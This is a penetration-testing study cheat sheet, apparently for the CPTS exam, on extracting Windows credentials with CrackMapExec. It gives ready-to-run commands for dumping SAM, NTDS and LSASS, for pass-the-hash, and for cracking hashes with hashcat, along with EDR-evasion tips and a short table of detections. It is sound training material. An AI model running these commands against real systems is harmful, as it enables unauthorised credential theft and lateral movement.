

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "Credential Access"
  - "Post-Exploitation"
date: "2026-09-06"
status: complete
difficulty: intermediate
---

# Finding Secrets & Credential Extraction

> **🎯 Objective:** Extract local and domain credentials from SAM, NTDS, LSA, and LSASS using CrackMapExec, and leverage them via Pass-the-Hash or offline cracking.

---

## 📋 Overview

Windows stores credentials in multiple locations. Post-exploitation revolves around identifying which store is accessible based on your current privileges (Local Admin vs. Domain Admin/DCSync) and extracting the data for lateral movement or privilege escalation.

**Key Concepts:**
- SAM (Local) vs. NTDS (Domain) Extraction
- Pass-the-Hash (PtH) Mechanics
- LSA Cached Credentials (DCC2) & Hashcat 2100
- LSASS Memory Dumping Techniques (`lsassy`, `procdump`, `handlekatz`, `nanodump`)

---

## 🔍 Phase 1: Database Extraction

### 1. Local SAM Database
Requires **Local Administrator** privileges on the target workstation/server.
```bash
# Dump local SAM hashes
cme smb <target> -u <user> -p '<pass>' --sam
cme winrm <target> -u <user> -p '<pass>' --sam
```

### 2. Active Directory NTDS Database
Requires **Domain Admin** or **DCSync** replication privileges on the Domain Controller.
```bash
# Dump all NTDS hashes (uses DRSUAPI replication by default)
cme smb <target_fqdn> -u <user> -p '<pass>' --ntds

# Dump NTDS using Volume Shadow Copy (VSS) method (alternative if DRSUAPI fails)
cme smb <target_fqdn> -u <user> -p '<pass>' --ntds vss

# Filter: Dump ONLY enabled accounts (reduces noise)
cme smb <target_fqdn> -u <user> -p '<pass>' --ntds --enabled

# Filter: Dump a specific high-value account (e.g., for Golden Ticket)
cme smb <target_fqdn> -u <user> -p '<pass>' --ntds --user krbtgt
```
> [!TIP] Parsing NTDS Output
> CME saves the raw dump to `~/.cme/logs/`. To quickly extract just the enabled usernames from the file:
> `cat <dump_file>.ntds | grep -iv disabled | cut -d ':' -f1`

---

## 💥 Phase 2: Leveraging Extracted Secrets

### Pass-the-Hash (PtH)
Use the `-H` flag instead of `-p` to authenticate using the NTLM hash directly. No cracking required.
```bash
# PtH via SMB
cme smb <target> -u Administrator -H 30b3783ce2abf1af70f77d0660cf3453 --local-auth

# PtH via WinRM (to execute commands)
cme winrm <target> -u Administrator -H 30b3783ce2abf1af70f77d0660cf3453 --local-auth -x whoami

# PtH via RDP
cme rdp <target> -u Administrator -H 30b3783ce2abf1af70f77d0660cf3453
```

### Cracking LSA Cached Credentials (DCC2)
DCC2 hashes **cannot** be used for PtH. They must be cracked offline.
```bash
# 1. Extract the DCC2 hash from the CME LSA dump file
# Format: $DCC2$10240#username#hash
cat ~/.cme/logs/<target>.cached | cut -d ':' -f 2 > dcc2_hashes.txt

# 2. Crack using Hashcat Module 2100 (MS Cache 2)
hashcat -m 2100 dcc2_hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## ⚔️ Phase 3: LSASS Memory Dumping

Extracting credentials from active memory requires **Local Administrator** or **SYSTEM** privileges. CME offers four modules; choose based on the target's EDR/AV posture.

| Module | Description | OPSEC / Evasion |
|---|---|---|
| **`lsassy`** | Remotely reads LSASS memory bytes via Impacket/pypykatz. | 🟢 **Best Default.** Minimal disk footprint, highly reliable. |
| **`nanodump`** | Hijacks *existing* handles to LSASS to create a minidump. | 🟢 **Most Evasive.** Avoids creating new, detectable handles. |
| **`handlekatz`** | Clones handles to LSASS to create an obfuscated dump. | 🟡 **Moderate.** Better than procdump, but still drops a binary. |
| **`procdump`** | Drops legit Sysinternals `procdump.exe`, dumps, and retrieves. | 🔴 **Noisy.** Drops known malicious LOLBIN to disk. High AV detection. |

### Execution Examples
```bash
# Recommended: Use lsassy
cme smb <target> -u <user> -p '<pass>' -M lsassy

# Maximum Stealth: Use nanodump
cme smb <target> -u <user> -p '<pass>' -M nanodump

# Fallback: Use procdump (if others fail)
cme smb <target> -u <user> -p '<pass>' -M procdump
```
*Note: All modules automatically clean up the dumped files from the target's `C$\Windows\Temp\` directory after retrieving them to your local `/tmp/` folder.*

---

## 🗺️ Exam Mental Model

```text
Got Local Admin? -> Dump SAM (--sam) & LSASS (-M lsassy) -> Check for Password Reuse.
Got Domain Admin/DCSync? -> Dump NTDS (--ntds) -> Pass-the-Hash to Domain Controller.
Need Cached Domain Creds? -> Dump LSA (--lsa) -> Format for Hashcat (-m 2100) -> Crack.
```

> [!SUCCESS] Credential Extraction Rule of Thumb
> Always try **`lsassy`** or **`nanodump`** first for LSASS extraction. They are significantly quieter than `procdump` and less likely to trigger EDR alerts. For NTDS, always use `--enabled` to save time and focus on active, exploitable accounts.

---

## 🛡️ Defensive Perspective

| Attack / Activity | Detection | Mitigation |
|---|---|---|
| NTDS Replication (DCSync) | Event ID 4662 (Object Access) for `DS-Replication-Get-Changes` by non-DC accounts. | Restrict DCSync rights strictly to Domain Controllers. Monitor for anomalous replication requests. |
| LSASS Memory Dumping | Sysmon Event ID 10 (ProcessAccess) showing non-system processes accessing `lsass.exe` with `0x10` (ProcessVmRead) permissions. | Enable Credential Guard (prevents plaintext/NTLM in LSASS). Deploy EDR rules blocking unauthorized LSASS access. |
| Pass-the-Hash | Event ID 4624 (Logon) with Logon Type 3 (Network) and Authentication Package `NTLM`. | Disable NTLM authentication where possible. Enforce SMB Signing. Implement Tiered Administration. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. `--sam` is for local accounts; `--ntds` is for domain accounts (requires DA/DCSync).
> 2. Use `-H` for Pass-the-Hash attacks; it works across SMB, WinRM, RDP, LDAP, and MSSQL.
> 3. LSA Cached Credentials (DCC2) **cannot** be passed; they must be cracked using Hashcat `-m 2100`.
> 4. `lsassy` and `nanodump` are the most OPSEC-safe methods for dumping LSASS memory.
> 5. Always filter NTDS dumps with `--enabled` to focus on active, high-value targets.

---

## 🔗 Related Topics

- [[Active Directory: DCSync & Replication Attacks]]
- [[Post-Exploitation: Pass-the-Hash (PtH) & Pass-the-Ticket (PtT)]]
- [[Evasion: Bypassing LSASS Protections (Credential Guard)]]
- [[Hashcat: Common Cheatsheet & Modules]]

---

## 🧪 Practice

- [ ] Dump the local SAM database on a compromised workstation and identify reusable local admin hashes.
- [ ] Dump the NTDS database from a Domain Controller, filtering only for `--enabled` accounts.
- [ ] Successfully authenticate to a target using Pass-the-Hash (`-H`) via WinRM.
- [ ] Extract LSA secrets, format a DCC2 hash, and crack it using `hashcat -m 2100`.
- [ ] Compare the output and execution footprint of `-M lsassy` vs `-M procdump` on a target machine.
```

Let me know if you are ready to move on to the final section on **Using CrackMapExec alongside a C2 framework**, or if you want to dive deeper into how DCC2 hashing works under the hood!